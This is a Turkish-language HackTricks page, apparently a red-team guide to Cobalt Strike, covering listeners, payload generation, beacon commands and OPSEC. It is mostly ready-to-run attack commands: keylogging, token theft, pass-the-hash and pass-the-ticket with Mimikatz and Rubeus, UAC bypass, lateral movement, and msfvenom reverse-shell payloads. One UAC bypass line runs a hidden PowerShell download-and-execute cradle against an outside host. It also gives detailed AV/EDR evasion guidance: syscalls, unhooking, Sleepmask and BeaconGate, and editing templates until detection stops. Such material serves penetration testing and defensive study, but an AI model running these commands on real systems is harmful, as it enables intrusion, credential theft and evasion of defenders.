# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Dinleyiciler

### <span class="translation-source-anchor" id="c2-listeners"></span>C2 Dinleyicileri

`Cobalt Strike -> Listeners -> Add/Edit` ardından nereden dinleyeceğinizi, hangi tür beacon kullanacağınızı (http, dns, smb...) ve daha fazlasını seçebilirsiniz.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Eşler Arası Dinleyiciler

Bu dinleyicilerin beacon'larının doğrudan C2 ile iletişim kurması gerekmez; diğer beacon'lar aracılığıyla iletişim kurabilirler.

`Cobalt Strike -> Listeners -> Add/Edit` ardından TCP veya SMB beacon'larını seçmeniz gerekir

* **TCP beacon, seçilen bağlantı noktasında bir dinleyici başlatır**. Bir TCP beacon'a bağlanmak için başka bir beacon'dan `connect <ip> <port>` komutunu kullanın
* **SMB beacon, seçilen ada sahip bir pipe üzerinde dinleme yapar**. Bir SMB beacon'a bağlanmak için `link [target] [pipe]` komutunu kullanmanız gerekir.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Yükleri Oluşturma ve Barındırma

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Dosyalarda yük oluşturma

`Attacks -> Packages ->`

* **`HTMLApplication`** , HTA dosyaları için
* **`MS Office Macro`** , makro içeren bir Office belgesi için
* **`Windows Executable`** , .exe, .dll veya hizmet .exe dosyası için
* **`Windows Executable (S)`** , **stagesiz** bir .exe, .dll veya hizmet .exe dosyası için (stagesiz, staged sürüme göre daha iyidir ve daha az IoC içerir)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Yükleri Oluşturma ve Barındırma

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Bu, Cobalt Strike'tan beacon'ı indirmek için bitsadmin, exe, powershell ve python gibi biçimlerde bir betik/çalıştırılabilir dosya oluşturur

#### <span class="translation-source-anchor" id="host-payloads"></span>Yükleri Barındırma

Bir web sunucusunda barındırmak istediğiniz dosya zaten varsa `Attacks -> Web Drive-by -> Host File` bölümüne gidip barındırılacak dosyayı ve web sunucusu yapılandırmasını seçin.

### <span class="translation-source-anchor" id="beacon-options"></span>Beacon Seçenekleri

<details>
<summary>Beacon seçenekleri ve komutları</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Özel implantlar / Linux Beacon'ları

- Özel bir aracının kayıt/check-in yapıp görevleri alabilmesi için yalnızca Cobalt Strike Team Server HTTP/S protokolünü (varsayılan Malleable C2 profili) konuşması gerekir. Görev atama ve çıktılar için Cobalt Strike kullanıcı arayüzünü yeniden kullanmak üzere profilde tanımlanan aynı URI'leri/başlıkları/metadata şifrelemesini uygulayın.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Bir Aggressor Script (ör. `CustomBeacon.cna`), Windows dışı beacon için yük oluşturma işlemini kapsayarak operatörlerin dinleyiciyi seçip ELF yüklerini doğrudan GUI üzerinden üretmesini sağlayabilir.
- Team Server'a sunulan örnek Linux görev işleyicileri: `sleep`, `cd`, `pwd`, `shell` (rastgele komutları çalıştırır), `ls`, `upload`, `download` ve `exit`. Bunlar, Team Server'ın beklediği görev kimliklerine karşılık gelir ve çıktıyı doğru biçimde döndürmek için sunucu tarafında uygulanmaları gerekir.
- Linux'ta BOF desteği, Beacon Object Files dosyalarının işlem içinde [TrustedSec'in ELFLoader](https://github.com/trustedsec/ELFLoader) aracıyla yüklenmesiyle eklenebilir (Outflank tarzı BOF'ları da destekler); böylece yeni işlemler başlatmadan, modüler sömürü sonrası işlemler implantın bağlamında/ayrıcalıklarıyla çalıştırılabilir.<sup>[[2]](#references)[[3]](#references)</sup>
  Ayrı bir BOF görev örneğiyle birlikte Linux yükleyici biçimleri ve işlem sınırlarına ilişkin uyarılar için bkz. [Linux BOF yükleyici biçimleri ve işlem sınırları](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Windows Beacon'larıyla pivot işlevselliği eşitliğini korumak için özel beacon'a bir SOCKS işleyicisi ekleyin: operatör `socks <port>` komutunu çalıştırdığında implant, operatör araçlarını güvenliği ihlal edilmiş Linux ana bilgisayarından iç ağlara yönlendirmek üzere yerel bir proxy açmalıdır.

## <span class="translation-source-anchor" id="opsec"></span>Operasyon güvenliği

### Execute-Assembly

**`execute-assembly`** , belirtilen programı çalıştırmak için uzak işlem enjeksiyonundan yararlanan bir **feda edilebilir işlem** kullanır. Bir işlemin içine kod enjekte etmek için her EDR'ın denetlediği belirli Windows API'leri kullanıldığından bu çok fazla iz bırakır. Ancak aynı işlem içinde bir şeyler yüklemek için kullanılabilecek bazı özel araçlar vardır:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Cobalt Strike'ta BOF'ları (Beacon Object Files) da kullanabilirsiniz: [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

`https://github.com/outflanknl/HelpColor` Aggressor Script'i, Cobalt Strike'ta komutların BOF (yeşil), Frok&Run (sarı) ve benzeri olup olmadığını renklerle belirten `helpx` komutunu oluşturur, ya da ProcessExecution, enjeksiyon ve benzeri türden olup olmadıklarını (kırmızı) gösterir. Bu, hangi komutların daha gizli olduğunu anlamaya yardımcı olur.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Modern işlem içi işlem sonrası yürütme

Güncel sürümler, klasik bir COFF BOF'un fazla kısıtlı kaldığı durumlarda iki alternatif sunuyor:

- **Beacon Interpreter** , C kodunu Team Server'da ara bayt koduna derler ve Beacon'a gömülü bir sanal makinede çalıştırır. Bayt kodu, yerel yürütülebilir kod yerine veri olarak kalır; böylece bir BOF'u yüklemek için normalde gereken ek yürütülebilir bellek ayırma ve RW'den RX'e izin geçişi önlenir. Betikler, Beacon API'sini içe aktarabilir ve BOF tarzı Dinamik İşlev Çözümleme (DFR) prototipleri tanımlayabilir.
- **BOF-PE** , geçerli Beacon'a eksiksiz bir EXE veya DLL yükler. Bu biçim, Beacon API'sini korurken normal PE içe aktarımlarını, özel durum işlemeyi, daha kapsamlı C++ kullanımını ve harici kitaplıkları destekler. Küçük bir COFF BOF'tan daha ağırdır; bu nedenle yalnızca ek çalışma zamanı gerektiğinde tercih edin.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Bu mekanizmalar yükleyiciyle ilgili sinyalleri azaltır; betiğin eylemlerinin veya Windows API çağrılarının oluşturduğu telemetriyi azaltmaz.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Kullanıcı gibi davranın

`Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` gibi olayları kontrol edebilirsiniz: 

- Security EID 4624 - Olağan çalışma saatlerini belirlemek için tüm etkileşimli oturum açma olaylarını kontrol edin.
- System EID 12,13 - Kapatma/başlatma/uyku sıklığını kontrol edin.
- Security EID 4624/4625 - Gelen/giden geçerli/geçersiz NTLM girişimlerini kontrol edin.
- Security EID 4648 - Bu olay, düz metin kimlik bilgileriyle oturum açıldığında oluşturulur. Olayı bir işlem oluşturduysa ikili dosya, kimlik bilgilerini bir yapılandırma dosyasında veya kodun içinde düz metin olarak bulunduruyor olabilir.

Cobalt Strike'ta `jump` kullanırken, yeni işlemin daha meşru görünmesi için `wmi_msbuild` yöntemini kullanmak daha iyidir.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Bilgisayar hesaplarını kullanın

Savunmacıların kullanıcıların oluşturduğu tuhaf davranışları kontrol etmesi yaygındır ve **hizmet hesaplarını ve `*$` gibi bilgisayar hesaplarını izlemelerinin dışında tutarlar**. Yanal hareket veya ayrıcalık yükseltme gerçekleştirmek için bu hesapları kullanabilirsiniz.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Aşamasız yükleri kullanın

Aşamasız yükler, C2 sunucusundan ikinci bir aşama indirmeleri gerekmediğinden aşamalı olanlara kıyasla daha az gürültülüdür. Bu, ilk bağlantıdan sonra ağ trafiği oluşturmamaları ve dolayısıyla ağ tabanlı savunmalar tarafından tespit edilme olasılıklarının azalması anlamına gelir.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Belirteçler ve Belirteç Deposu

Belirteçleri çalarken veya oluştururken dikkatli olun; EDR, iş parçacığı belirteçlerini sıralayabilir ve işlem içinde **başka bir kullanıcıya ait bir belirteci** veya hatta SYSTEM belirtecini tespit edebilir.

Bu özellik, belirteçleri **her işaretçi başına** depolamanıza olanak tanır; böylece aynı belirteci tekrar tekrar çalmanız gerekmez. Bu, yanal hareket için veya çalınmış bir belirteci birden çok kez kullanmanız gerektiğinde yararlıdır:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store göster
- `token-store use <id>`
- `token-store remove <id>`
- Token deposundaki tüm öğeleri kaldır

Yanal hareket sırasında genellikle yeni bir belirteç oluşturmak ya da hash'i geçir saldırısı yapmak yerine **bir belirteci çalmak** daha iyidir.

### <span class="translation-source-anchor" id="guardrails"></span>Koruma Kuralları

Cobalt Strike, savunmacılar tarafından tespit edilebilecek belirli komutların veya eylemlerin kullanılmasını önlemeye yardımcı olan **Koruma Kuralları** adlı bir özelliğe sahiptir. Koruma Kuralları; yanal hareket veya ayrıcalık yükseltme için yaygın olarak kullanılan `make_token`, `jump`, `remote-exec` gibi belirli komutları engelleyecek şekilde yapılandırılabilir.

Ayrıca [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) deposu, bir yükü çalıştırmadan önce göz önünde bulundurabileceğiniz bazı kontroller ve fikirler de içerir.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Bilet şifrelemesi

Bir AD ortamında biletlerin şifrelenmesine dikkat edin. Bazı araçlar varsayılan olarak Kerberos biletleri için AES şifrelemesinden daha zayıf olan RC4 şifrelemesini kullanır; güncel ortamlar varsayılan olarak AES kullanır. Zayıf şifreleme algoritmalarını izleyen savunmacılar bunu tespit edebilir.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Varsayılanlardan kaçının

Cobalt Strike kullanırken SMB kanallarının adı varsayılan olarak `msagent_####` ve `"status_####` olur. Bu adları değiştirin. Mevcut kanalların adlarını Cobalt Strike'ta şu komutla kontrol edebilirsiniz: `ls \\.\pipe\`

Ayrıca SSH oturumlarında `\\.\pipe\postex_ssh_####` adlı bir kanal oluşturulur. `set ssh_pipename "<new_name>";` ile değiştirin.

Ayrıca post-exploitation saldırılarında `\\.\pipe\postex_####` kanalları `set pipename "<new_name>"` ile değiştirilebilir.

Cobalt Strike profillerinde aşağıdakiler gibi öğeleri de değiştirebilirsiniz:

- `rwx` kullanmaktan kaçınma
- `process-inject {...}` bloğunda süreç enjeksiyonu davranışının nasıl çalıştığı (hangi API'lerin kullanılacağı)
- `post-ex {…}` bloğunda “çatalla ve çalıştır”ın nasıl işlediği
- Uyku süresi
- Belleğe yüklenecek ikili dosyaların azami boyutu
- `stage {...}` bloğuyla bellek ayak izi ve DLL içeriği
- Ağ trafiği

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask ve BeaconGate

Sleepmask, Beacon ve izlenen yığın ayırımlarını etkin değilken dönüştürür, ardından görev yürütülmesi için geri yükler. Güncel sürümler varsayılan olarak kaçınmacı bir seçenek sunar; ancak bellek düzeni, ayırma veya çağrı yığını gereksinimleri farklı olduğunda özel Sleepmask BOF'ları kullanışlı olmaya devam eder. 4.13 itibarıyla varsayılan Sleepmask, BeaconGate üzerinden vekil olarak kullanılan API'lerin dönüş adresini de taklit eder.<sup>[[8]](#references)</sup>

**BeaconGate** bu tasarımı `Sleep` ötesine taşır: seçili WinAPI çağrıları `FUNCTION_CALL` yapıları olarak temsil edilir ve çağrı yürütülürken Beacon'ı maskeleyebilen Sleepmask BOF'una iletilir. Profil, bir grubu (`Comms`, `Core`, `Cleanup` veya `All`) ya da yalnızca tek tek API'leri denetleyebilir:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

`beacon_gate` altında listelenen bir API için geçit, `syscall_method` ayarına öncelik kazanır; listelenmeyen API'ler yapılandırılmış syscall yöntemini kullanmaya devam edebilir. `beacon_gate disable` ve `beacon_gate enable`, özelliği çalışma zamanında açıp kapatır. `All` seçeneğini düşünmeden etkinleştirmeyin: `ps` gibi komutlar tekrar tekrar `OpenProcess`/`CloseHandle` çağırır ve her çağrı Beacon'ı maskeleyip maskelemeyi kaldırdığında CPU kullanımında ani artışa yol açabilir. Sleepmask-VS, özel geçitleri canlı bir implant üzerinden tekrar tekrar sınamadan hata ayıklamak için taklit edilmiş Beacon/Sleepmask durumu sağlar.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Gürültülü süreç enjeksiyonları

Bir sürece kod enjekte etmek genellikle çok fazla gürültü yaratır; bunun nedeni **normalde hiçbir sürecin bu eylemi gerçekleştirmemesi ve bunu yapmanın yollarının çok sınırlı olmasıdır**. Bu nedenle davranış tabanlı algılama sistemleri tarafından tespit edilebilir. Ayrıca, **diskte bulunmayan kod içeren iş parçacıklarını** tarayan EDR'ler tarafından da tespit edilebilir (JIT kullanan tarayıcılar gibi süreçlerde bu durum yaygındır). Örnek: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID ve PPID ilişkileri

Yeni bir süreç oluştururken tespit edilmekten kaçınmak için süreçler arasında **normal bir ebeveyn-çocuk** ilişkisini korumak önemlidir. svchost.exec, iexplorer.exe'yi çalıştırıyorsa bu şüpheli görünür; çünkü normal bir Windows ortamında svchost.exe, iexplorer.exe'nin ebeveyni değildir.

Cobalt Strike'ta varsayılan olarak yeni bir beacon oluşturulduğunda, yeni dinleyiciyi çalıştırmak için **`rundll32.exe`** kullanan bir süreç oluşturulur. Bu pek gizli değildir ve EDR'ler tarafından kolayca tespit edilebilir. Ayrıca `rundll32.exe` hiçbir argüman olmadan çalıştırılır ve bu da daha şüpheli görünmesine yol açar.

Aşağıdaki Cobalt Strike komutuyla, yeni beacon'ı başlatacak farklı bir süreç belirleyerek tespit edilmesini zorlaştırabilirsiniz:

```bash
spawnto x86 svchost.exe
```

Bu ayarı bir profilde de değiştirebilirsiniz: **`spawnto_x86` ve `spawnto_x64`** .

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Saldırgan trafiğini yönlendirme

Saldırganların bazen Linux makinelerinde bile araçları yerel olarak çalıştırabilmesi ve kurbanlardan gelen trafiği araca yönlendirebilmesi gerekir (ör. NTLM relay).

Ayrıca, pass-the-hash veya pass-the-ticket saldırısı gerçekleştirmek için saldırganın bu hash'i veya bileti yerel olarak kendi LSASS sürecine **eklemesi** ve ardından kurban makinenin LSASS sürecini değiştirmek yerine buradan başka sistemlere geçiş yapması bazen daha gizli kalmasını sağlar.

Ancak, arka kapı sürecinizden alışılmadık trafik (Kerberos?) gönderiyor olabileceğiniz için **oluşturulan trafiğe dikkat etmeniz** gerekir. Bunun için bir tarayıcı sürecine geçebilirsiniz (ancak bir sürece kendinizi enjekte ederken yakalanabilirsiniz; bu yüzden bunu gizlice yapmanın bir yolunu düşünün).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Antivirüslerden kaçınma

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>AV/AMSI/ETW atlatma

Şu sayfaya göz atın:


{{#ref}}
av-bypass.md
{{#endref}}


#### <span class="translation-source-anchor" id="artifact-kit"></span>Yapı Kiti

Genellikle `/opt/cobaltstrike/artifact-kit` içinde, Cobalt Strike'ın ikili beacon'ları oluşturmak için kullanacağı yüklerin kodunu ve önceden derlenmiş şablonlarını (`/src-common` içinde) bulabilirsiniz.

Oluşturulan arka kapıyla (veya yalnızca derlenmiş şablonla) [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) kullanarak Defender'ı tetikleyen şeyi bulabilirsiniz. Bu genellikle bir dizgedir. Dolayısıyla, bu dizgenin son ikili dosyada görünmemesi için arka kapıyı oluşturan kodu değiştirebilirsiniz.

Kodu değiştirdikten sonra aynı dizinden `./build.sh` komutunu çalıştırın ve `dist-pipe/` klasörünü Windows istemcisindeki `C:\Tools\cobaltstrike\ArtifactKit` dizinine kopyalayın.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Cobalt Strike'a yüklenenler yerine istediğimiz disk kaynaklarını kullanmasını belirtmek için saldırgan betiği `dist-pipe\artifact.cna` dosyasını yüklemeyi unutmayın.

#### <span class="translation-source-anchor" id="resource-kit"></span>Kaynak Kiti

ResourceKit klasörü PowerShell, VBA ve HTA dahil Cobalt Strike'ın betik tabanlı yükleri için şablonlar içerir.

Şablonlarla [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) kullanarak Defender'ın (bu durumda AMSI'nin) neyi beğenmediğini bulabilir ve bunu değiştirebilirsiniz:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Tespit edilen satırları değiştirerek yakalanmayacak bir şablon oluşturabilirsiniz.

Cobalt Strike'a yüklenenler yerine istediğimiz disk kaynaklarını kullanmasını belirtmek için saldırgan betiği `ResourceKit\resources.cna` dosyasını yüklemeyi unutmayın.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>İşlev kancaları | Sistem çağrıları

İşlev kancalama, EDR'lerin kötü amaçlı etkinlikleri tespit etmek için kullandığı çok yaygın bir yöntemdir. Cobalt Strike, standart Windows API çağrıları yerine **sistem çağrıları** kullanarak **`None`** yapılandırmasıyla bu kancaları atlatmanıza veya **`Direct`** ayarıyla bir işlevin `Nt*` sürümünü kullanmanıza olanak tanır; ya da değiştirilebilir profildeki **`Indirect`** seçeneğiyle `Nt*` işlevinin üzerinden atlayabilirsiniz. Sisteme bağlı olarak seçeneklerden biri diğerinden daha gizli olabilir.

Bu, profilde veya **`syscall-method`** komutu kullanılarak ayarlanabilir.

 Ancak bu da fazla gürültüye neden olabilir.

Cobalt Strike'ın işlev kancalarını atlatmak için sunduğu seçeneklerden biri, bu kancaları şu komutla kaldırmaktır: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Hangi işlevlerin kancalandığını [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) veya [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector) ile de kontrol edebilirsiniz.




<details>
<summary>Diğer Cobalt Strike komutları</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Cobalt Strike Linux Beacon (özel implant PoC'si)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader ve Linux BOF'ları](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOF şablonu](https://github.com/outflanknl/nix_bof_template)
- [4] [Unit42'nin Cobalt Strike meta veri şifrelemesi analizi](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [SANS ISC'nin Cobalt Strike trafiği hakkındaki günlüğü](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Çeviride Kayboldu](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: BeaconGate'ten Geçiş](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
